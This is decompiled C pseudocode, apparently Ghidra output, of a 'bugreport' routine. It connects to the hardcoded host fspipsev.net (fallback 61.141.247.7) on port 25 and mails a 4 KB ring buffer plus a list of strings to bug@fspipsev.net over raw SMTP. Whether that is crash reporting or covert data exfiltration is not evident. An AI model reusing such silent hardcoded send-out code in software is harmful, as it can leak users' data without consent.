/* 0000cac4 FUN_0000cac4 */

undefined4 FUN_0000cac4(void)

{
  char *__s1;
  int *piVar1;
  int iVar2;
  FILE *pFVar3;
  int iVar4;
  ssize_t sVar5;
  char *pcVar6;
  void *__src;
  size_t sVar7;
  char *__s;
  uint __n;
  int iVar8;
  undefined4 *puVar9;
  undefined2 local_38;
  undefined2 local_36;
  in_addr aiStack_34 [4];
  
  iVar2 = FUN_0000d330(DAT_0000cf38 /* "fspipsev.net" */,&local_38,0x10);
  if (iVar2 < 0) {
    local_38 = 2;
    inet_aton(DAT_0000cf3c /* "61.141.247.7" */,aiStack_34);
  }
  local_36 = 0x1900;
  iVar2 = FUN_0000d3b0(0xffffffff,&local_38,0x10);
  if (iVar2 < 0) {
    pFVar3 = (FILE *)*DAT_0000cf40;
    pcVar6 = DAT_0000cf44 /* "bugreport: E%.03d cannot connect to server!\n" */;
  }
  else {
    iVar4 = FUN_0000ca24(iVar2,0x50);
    pcVar6 = DAT_0000cf4c;
    if (iVar4 < 0) {
      pFVar3 = (FILE *)*DAT_0000cf40;
      pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
    }
    else {
      DAT_0000cf4c[iVar4] = '\0';
      iVar4 = strncmp(pcVar6,DAT_0000cf50 /* "220" */,3);
      if (iVar4 != 0) {
        pFVar3 = (FILE *)*DAT_0000cf40;
        goto LAB_0000cefc;
      }
      sVar5 = write(iVar2,DAT_0000cf58 /* "HELO fspipsev.net\r\n" */,0x13);
      if (sVar5 < 0) {
        pFVar3 = (FILE *)*DAT_0000cf40;
        pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
      }
      else {
        iVar4 = FUN_0000ca24(iVar2,0x61);
        if (iVar4 < 0) {
          pFVar3 = (FILE *)*DAT_0000cf40;
          pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
        }
        else {
          pcVar6[iVar4] = '\0';
          iVar4 = strncmp(pcVar6,DAT_0000cf5c /* "250" */,3);
          if (iVar4 != 0) {
            pFVar3 = (FILE *)*DAT_0000cf40;
            goto LAB_0000cefc;
          }
          sVar5 = write(iVar2,DAT_0000cf60 /* "MAIL FROM:<bug@fspipsev.net>\r\n" */,0x1e);
          if (sVar5 < 0) {
            pFVar3 = (FILE *)*DAT_0000cf40;
            pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
          }
          else {
            iVar4 = FUN_0000ca24(iVar2,0x72);
            if (iVar4 < 0) {
              pFVar3 = (FILE *)*DAT_0000cf40;
              pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
            }
            else {
              pcVar6[iVar4] = '\0';
              iVar4 = strncmp(pcVar6,DAT_0000cf5c /* "250" */,3);
              if (iVar4 != 0) {
                pFVar3 = (FILE *)*DAT_0000cf40;
                goto LAB_0000cefc;
              }
              sVar5 = write(iVar2,DAT_0000cf64 /* "RCPT TO:<bug@fspipsev.net>\r\n" */,0x1c);
              if (sVar5 < 0) {
                pFVar3 = (FILE *)*DAT_0000cf40;
                pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
              }
              else {
                iVar4 = FUN_0000ca24(iVar2,0x83);
                pcVar6 = DAT_0000cf4c;
                if (iVar4 < 0) {
                  pFVar3 = (FILE *)*DAT_0000cf40;
                  pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
                }
                else {
                  DAT_0000cf4c[iVar4] = '\0';
                  iVar4 = strncmp(pcVar6,DAT_0000cf5c /* "250" */,3);
                  if (iVar4 != 0) {
                    pFVar3 = (FILE *)*DAT_0000cf40;
                    goto LAB_0000cefc;
                  }
                  sVar5 = write(iVar2,DAT_0000cf68 /* "DATA\r\n" */,6);
                  if (sVar5 < 0) {
                    pFVar3 = (FILE *)*DAT_0000cf40;
                    pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
                  }
                  else {
                    iVar4 = FUN_0000ca24(iVar2,0x94);
                    if (iVar4 < 0) {
                      pFVar3 = (FILE *)*DAT_0000cf40;
                      pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
                    }
                    else {
                      pcVar6[iVar4] = '\0';
                      iVar4 = strncmp(pcVar6,DAT_0000cf6c /* "354" */,3);
                      if (iVar4 != 0) {
                        pFVar3 = (FILE *)*DAT_0000cf40;
LAB_0000cefc:
                        fprintf(pFVar3,DAT_0000cf54 /* "bugreport: E%.03d: server error: %s\n" */);
                        return 0xffffffff;
                      }
                      __n = *(uint *)(DAT_0000cf70 + 8);
                      __src = (void *)(DAT_0000cf70 + 0xc);
                      if (__n < 0x1001) {
                        memcpy(pcVar6,__src,__n);
                      }
                      else {
                        sVar7 = (~(__n - 0x1000) & 0xfff) + 1;
                        *(uint *)(DAT_0000cf70 + 8) = __n - 0x1000;
                        memcpy(pcVar6,(void *)((int)__src + (__n & 0xfff)),sVar7);
                        memcpy(pcVar6 + sVar7,__src,0x1000 - sVar7);
                        __n = 0x1000;
                      }
                      pcVar6 = DAT_0000cf4c;
                      DAT_0000cf4c[__n] = '\n';
                      pcVar6[__n + 1] = '\n';
                      piVar1 = DAT_0000cf74;
                      iVar4 = 0;
                      iVar8 = __n + 2;
                      while( true ) {
                        __s1 = DAT_0000cf4c;
                        __s = *(char **)(*piVar1 + iVar4);
                        puVar9 = (undefined4 *)(*piVar1 + iVar4);
                        iVar4 = iVar4 + 4;
                        if (__s == (char *)0x0) break;
                        sVar7 = strlen(__s);
                        memcpy(pcVar6 + iVar8,__s,sVar7);
                        sVar7 = strlen((char *)*puVar9);
                        pcVar6[sVar7 + iVar8] = '\n';
                        iVar8 = sVar7 + iVar8 + 1;
                      }
                      DAT_0000cf4c[iVar8] = '\n';
                      puVar9 = DAT_0000cf40;
                      __s1[iVar8 + 1] = '\n';
                      memcpy(__s1 + iVar8 + 2,DAT_0000cf78 /* ".\r\n" */,3);
                      fwrite(__s1,iVar8 + 5U,1,(FILE *)*puVar9);
                      sVar5 = write(iVar2,__s1,iVar8 + 5U);
                      if (sVar5 < 0) {
                        pFVar3 = (FILE *)*puVar9;
                        pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
                      }
                      else {
                        iVar4 = FUN_0000ca24(iVar2,0xc1);
                        if (-1 < iVar4) {
                          __s1[iVar4] = '\0';
                          iVar4 = strncmp(__s1,DAT_0000cf5c /* "250" */,3);
                          if (iVar4 == 0) {
                            write(iVar2,DAT_0000cf7c /* "QUIT\r\n" */,7);
                            FUN_0000ca24(iVar2,0xcd);
                            close(iVar2);
                            return 0;
                          }
                          pFVar3 = (FILE *)*puVar9;
                          goto LAB_0000cefc;
                        }
                        pFVar3 = (FILE *)*puVar9;
                        pcVar6 = DAT_0000cf48 /* "bugreport: E%.03d: connection error\n" */;
                      }
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
  fprintf(pFVar3,pcVar6);
  return 0xffffffff;
}


